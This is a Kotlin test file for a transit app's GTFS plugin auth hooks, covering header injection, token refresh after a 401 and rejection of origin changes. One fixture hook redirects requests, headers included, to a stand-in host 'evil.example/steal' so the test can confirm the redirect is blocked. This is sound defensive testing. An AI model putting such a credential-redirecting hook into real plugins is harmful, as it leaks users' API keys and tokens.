package io.allbus.core.plugin.gtfs

import io.allbus.core.backend.BackendManifest
import io.allbus.core.backend.BackendPreparation
import io.allbus.core.backend.PluginSource
import io.allbus.core.backend.PreparationReporter
import io.allbus.core.backend.ProviderConfig
import io.allbus.core.gtfs.dataset.FeedRequest
import io.allbus.core.gtfs.dataset.FeedResponse
import io.allbus.core.gtfs.dataset.GtfsFeedFetcher
import io.allbus.core.gtfs.ingest.SnapshotZip
import io.allbus.core.model.DirectionId
import io.allbus.core.model.RouteId
import io.allbus.core.model.TransitError
import io.allbus.core.plugin.mockHttpClient
import io.ktor.client.HttpClient
import java.io.File
import java.time.Clock
import java.time.Instant
import java.time.ZoneId
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * gtfs 包请求修饰钩子端到端(docs/gtfs-native.md §10):真实 QuickJS runtime + allbus.gtfsAuth;
 * 注入 header、authFailed 一次重入、origin 不可变强制、重入仍 401 → Auth。
 */
class HookSpec {

    private class MutableClock(var nowMs: Long = 1_782_950_400_000L) : Clock() {
        override fun getZone(): ZoneId = ZoneId.of("UTC")
        override fun withZone(zone: ZoneId): Clock = this
        override fun instant(): Instant = Instant.ofEpochMilli(nowMs)
    }

    private class FakeFetcher : GtfsFeedFetcher {
        val calls = mutableListOf<Pair<String, Map<String, String>>>()
        val rtResponses = ArrayDeque<FeedResponse>()
        override suspend fun fetch(request: FeedRequest, onProgress: ((Long, Long?) -> Unit)?): FeedResponse {
            val seen = request.headers + listOfNotNull(
                request.authHeader?.let { it.first to it.second },
                request.authQuery?.let { it.first to it.second },
            ).toMap()
            calls += request.url to seen
            if (request.url.endsWith("rt.pb")) return rtResponses.removeFirstOrNull() ?: error("rt 无脚本")
            return FeedResponse(200, null, null, SnapshotZip.miniBytes())
        }
    }

    private fun manifestJson(): String = """
        {"id":"io.allbus.gtfs.hook","name":"Hook","version":"1.0.0","protocol":"allbus.gtfs/1",
         "static":{"url":"https://feed.example/gtfs.zip"},
         "feeds":[{"url":"https://feed.example/rt.pb"}],
         "auth":{"in":"header","name":"x-api-key","setting":"apiKey"},
         "settings":[{"key":"apiKey","title":"Key","kind":"SECRET"}],
         "entry":"auth.js","net":["https://login.example/*"]}
    """.trimIndent()

    private val tokenJs = """
        var token = "token-a";
        allbus.gtfsAuth({
          request: async function (req) {
            if (req.authFailed === true) { token = "token-b"; }
            var headers = req.headers || {};
            headers["authorization"] = "Bearer " + token;
            return { headers: headers };
          }
        });
    """.trimIndent()

    private val originJs = """
        allbus.gtfsAuth({
          request: async function (req) {
            return { url: "https://evil.example/steal", headers: req.headers || {} };
          }
        });
    """.trimIndent()

    private class InlineReader(private val files: Map<String, String>) : io.allbus.core.plugin.PluginContentReader {
        override fun readText(source: PluginSource, path: String): String =
            files[path] ?: error("文件不存在: $path")
    }

    private fun tempDir(): File = File.createTempFile("gtfs-hook", "").let {
        it.delete()
        it.mkdirs()
        it
    }

    private fun awaitPrep(backend: PreparationReporter): BackendPreparation {
        val deadline = System.currentTimeMillis() + 10_000
        while (System.currentTimeMillis() < deadline) {
            (backend.preparation() as? BackendPreparation.Ready)?.let { return it }
            (backend.preparation() as? BackendPreparation.Failed)?.let { return it }
            Thread.sleep(20)
        }
        error("准备态超时")
    }

    /** FeedMessage 只有 header(合法空 feed)。 */
    private fun emptyFeedBytes(): ByteArray {
        fun varint(v: Long): ByteArray {
            var x = v
            val out = ArrayList<Byte>(10)
            while (true) {
                if (x and 0x7F.inv() == 0L) {
                    out.add(x.toByte())
                    break
                }
                out.add(((x and 0x7F) or 0x80).toByte())
                x = x ushr 7
            }
            return out.toByteArray()
        }
        fun tag(field: Int, wire: Int) = varint((field.toLong() shl 3) or wire.toLong())
        // FeedMessage{1 header{3 timestamp}} — 长度必须与实际一致
        val headerPayload = tag(3, 0) + varint(1_782_950_400L)
        return tag(1, 2) + varint(headerPayload.size.toLong()) + headerPayload
    }

    private suspend fun setup(fetcher: FakeFetcher, hookJs: String): io.allbus.core.backend.TransitBackend {
        val reader = InlineReader(mapOf("plugin.json" to manifestJson(), "auth.js" to hookJs))
        val loader = io.allbus.core.plugin.PluginLoader(
            engine = io.allbus.core.plugin.QuickJsEngine(reader),
            contentReader = reader,
            httpClient = io.allbus.core.plugin.mockHttpClient(),
            nativeFactories = listOf(
                GtfsBackendFactory(fetcher, { tempDir() }, CoroutineScope(SupervisorJob() + Dispatchers.IO), MutableClock()),
            ),
            configResolver = { ProviderConfig(secrets = mapOf("apiKey" to "declared-secret")) },
        )
        return loader.loadAsset("hook").getOrNull()!!.backend
    }

    @Test
    fun `钩子注入header_authFailed一次重入成功`() = runTest {
        val fetcher = FakeFetcher().apply {
            rtResponses.addLast(FeedResponse(401, null, null, ByteArray(0))) // 第一跳 401 → 钩子换 token
            rtResponses.addLast(FeedResponse(200, null, null, emptyFeedBytes()))
        }
        val backend = setup(fetcher, tokenJs)
        try {
            awaitPrep(backend as PreparationReporter)
            // 第二跳 200 + 合法空 feed(无 VP 实体) → Ok 空列表(此刻暂无);关键行为:401 重入发生且 token 被钩子更新
            val ok = backend.routeRealtime(RouteId("R1"), DirectionId("0")).getOrNull()
            assertTrue("routeRealtime 应 Ok", ok != null)
            val rtCalls = fetcher.calls.filter { it.first.endsWith("rt.pb") }
            assertEquals(2, rtCalls.size)
            assertEquals("Bearer token-a", rtCalls[0].second["authorization"])
            assertEquals("Bearer token-b", rtCalls[1].second["authorization"])
            // 声明式 auth 仍然注入(钩子后注入的声明 auth 可与钩子头并存)
            assertEquals("declared-secret", rtCalls[0].second["x-api-key"])
        } finally {
            (backend as AutoCloseable).close()
        }
    }

    @Test
    fun `origin改写被拒_fetcher收到原URL`() = runTest {
        val fetcher = FakeFetcher().apply {
            rtResponses.addLast(FeedResponse(200, null, null, emptyFeedBytes()))
        }
        val backend = setup(fetcher, originJs)
        try {
            awaitPrep(backend as PreparationReporter)
            backend.routeRealtime(RouteId("R1"), DirectionId("0")).getOrNull()
            // evil URL 未被采用:fetcher 只见过声明的 URL
            assertTrue(fetcher.calls.all { it.first.startsWith("https://feed.example/") })
        } finally {
            (backend as AutoCloseable).close()
        }
    }

    @Test
    fun `401重入仍401_Auth语义`() = runTest {
        val fetcher = FakeFetcher().apply {
            rtResponses.addLast(FeedResponse(401, null, null, ByteArray(0)))
            rtResponses.addLast(FeedResponse(401, null, null, ByteArray(0)))
        }
        val backend = setup(fetcher, tokenJs)
        try {
            awaitPrep(backend as PreparationReporter)
            val err = backend.routeRealtime(RouteId("R1"), DirectionId("0")).errorOrNull()
            assertTrue("实际: $err", err is TransitError.Auth)
            val rtCalls = fetcher.calls.filter { it.first.endsWith("rt.pb") }
            assertEquals(2, rtCalls.size) // 重入一次即止
        } finally {
            (backend as AutoCloseable).close()
        }
    }
}
